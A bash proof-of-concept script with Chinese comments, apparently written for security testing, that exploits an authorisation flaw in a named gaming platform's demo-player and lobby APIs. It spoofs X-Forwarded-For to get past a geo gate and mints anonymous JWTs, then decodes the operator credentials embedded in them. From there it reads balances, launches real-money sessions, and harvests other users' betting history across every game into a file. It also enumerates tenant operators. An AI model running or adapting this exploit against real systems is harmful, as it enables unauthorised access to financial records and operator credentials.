#!/bin/bash
# SabaPlay / playvgames 匿名 GetDemoPlayer → Lobby 越权 PoC
# 用法: ./poc.sh https://<host>
# 前置：无需账号/Cookie；地域闸门用 X-Forwarded-For: 1.32.0.1 绕过（或先 GET /en?openHistory=1）
HOST="${1:-https://<host>}"
TS=$(date -u +%Y-%m-%dT%H:%M:%SZ)
H=(-H 'X-Forwarded-For: 1.32.0.1' -H 'Content-Type: application/json')

echo "[*] 0) 地域闸门探测（看是否回显 x-debug-country-code）"
curl -s -D- -o /dev/null "${H[@]}" "$HOST/en" | grep -i 'x-debug-country-code' ; echo

echo "[*] 1) 匿名签发 JWT（无需任何凭据）"
RESP=$(curl -s "${H[@]}" -X POST "$HOST/api/v2/DemoSite/GetDemoPlayer" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"Platform\":0}}")
echo "$RESP"
TOK=$(echo "$RESP" | python3 -c 'import json,sys;print(json.load(sys.stdin)["Payload"]["Token"])')
echo "[+] Token: ${TOK:0:40}..."

echo "[*] 1b) 解 JWT payload（确认 operatorCustId / operatorPwd 明文；输出请脱敏后再外传）"
echo "$TOK" | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null; echo

AUTH=(-H "Authorization: Bearer $TOK")

echo "[*] 2) GetBalance —— 判据: ErrorCode=0 且 Payload.Balance 为真实数值（多次变化=真账本）"
curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetBalance" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{}}"; echo

echo "[*] 2b) GetCdnDomain —— 取前端/CDN 配置面"
curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetCdnDomain" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{}}"; echo

echo "[*] 3) GetGames —— 全量游戏目录"
curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetGames" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"Language\":\"en\",\"CategoryId\":\"\"}}" | head -c 800; echo

echo "[*] 3b) 提取全部 GameId 用于批量历史/启动遍历"
GIDS=$(curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetGames" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"Language\":\"en\",\"CategoryId\":\"\"}}" \
  | python3 -c 'import json,sys
d=json.load(sys.stdin)
def walk(o):
    if isinstance(o,dict):
        if "GameId" in o: yield o["GameId"]
        for v in o.values(): yield from walk(v)
    elif isinstance(o,list):
        for v in o: yield from walk(v)
print("\n".join(str(x) for x in dict.fromkeys(walk(d))))' 2>/dev/null)

echo "[*] 4) LaunchGame —— 判据: 200 且 Payload.ReturnUrl 指向第三方 playvgames 真实会话 token"
echo "    （GameMode 先试 real；demo 与 real 返回同一 ReturnUrl 说明 demo 通道直开真会话）"
for GM in real demo; do
  echo "--- GameMode=$GM"
  curl -s "${H[@]}" "${AUTH[@]}" -H "Saba-Play-Lobby-Url: $HOST" -X POST "$HOST/api/v2/SabaPlayLobby/LaunchGame" \
    -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"GameId\":\"13564\",\"GameMode\":\"$GM\",\"Language\":\"en\",\"BrowserUserAgent\":\"Mozilla/5.0\"}}"; echo
done

echo "[*] 5) GetGameHistory —— 真实下注流水（必须带 GameId+Language+Begin/EndDateTime；否则 1007）"
# 单款示例；批量遍历请看下面 5b
BEG=$(date -u -d '-30 days' +%Y-%m-%dT%H:%M:%SZ)
curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetGameHistory" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"Language\":\"en\",\"GameId\":\"13564\",\"BeginDateTime\":\"$BEG\",\"EndDateTime\":\"$TS\"}}"; echo
# 判据：Payload.Tickets[].TicketId/Stake/WinLose/GsGameRoundId 非空、ResultUrl 指向 result.playvgames.com（结果页仅7天有效）

echo "[*] 5b) 批量遍历全部 GameId 收集 Tickets（落盘 tickets.json）"
BEGL=$(date -u -d '-40 days' +%Y-%m-%dT%H:%M:%SZ)
python3 - "$HOST" "$TOK" "$BEGL" "$TS" <<'PY' <<<"$GIDS"
import sys,json,urllib.request
host,tok,beg,end=sys.argv[1:5]
gids=[l.strip() for l in sys.stdin if l.strip()]
body=lambda p: json.dumps({"Seq":"a","TimeStamp":end,"Payload":p}).encode()
def post(path,p,extra=None):
    r=urllib.request.Request(host.rstrip("/")+path,data=body(p),
        headers={"Authorization":"Bearer "+tok,"Content-Type":"application/json",**(extra or {})})
    return json.load(urllib.request.urlopen(r,timeout=30))
allt=[]
for g in gids:
    try:
        r=post("/api/v2/SabaPlayLobby/GetGameHistory",
               {"Language":"en","GameId":g,"BeginDateTime":beg,"EndDateTime":end})
    except Exception as e:
        print("[!]",g,e); continue
    ts=(r.get("Payload") or {}).get("Tickets") or []
    if ts: print("[+] GameId=%s tickets=%d"%(g,len(ts)))
    allt+=ts
json.dump(allt,open("tickets.json","w"),ensure_ascii=False,indent=1)
stake=sum(float(t.get("Stake") or 0) for t in allt)
wl=sum(float(t.get("WinLose") or 0) for t in allt)
print("[=] total tickets=%d  Stake=%.2f  WinLose=%.2f  -> tickets.json"%(len(allt),stake,wl))
PY

echo "[*] 6) 租户枚举 —— Platform 是租户选择器，遍历可换运营商（余额各异）"
for p in 0 1 2 3; do
  R=$(curl -s "${H[@]}" -X POST "$HOST/api/v2/DemoSite/GetDemoPlayer" -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"Platform\":$p}}")
  echo "Platform=$p -> $(echo "$R" | python3 -c 'import json,sys;print(json.load(sys.stdin)["Payload"].get("OperatorCustomerName"))')"
done

echo "[*] 7) 写面边界（预期失败，说明只能读）"
curl -s "${H[@]}" "${AUTH[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/SetFavoriteGame" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{\"GameId\":\"13564\",\"IsFavorite\":true,\"Language\":\"en\"}}"; echo
# 预期: {"ErrorCode":1002,"ErrorMsg":"LaunchLobby cache not found"}

echo "[*] 8) 对照：无 Authorization"
curl -s -o /dev/null -w 'no-auth GetBalance -> HTTP %{http_code}\n' "${H[@]}" -X POST "$HOST/api/v2/SabaPlayLobby/GetBalance" \
  -d "{\"Seq\":\"a\",\"TimeStamp\":\"$TS\",\"Payload\":{}}"
# 预期: 401 {"message":"Unauthorized"}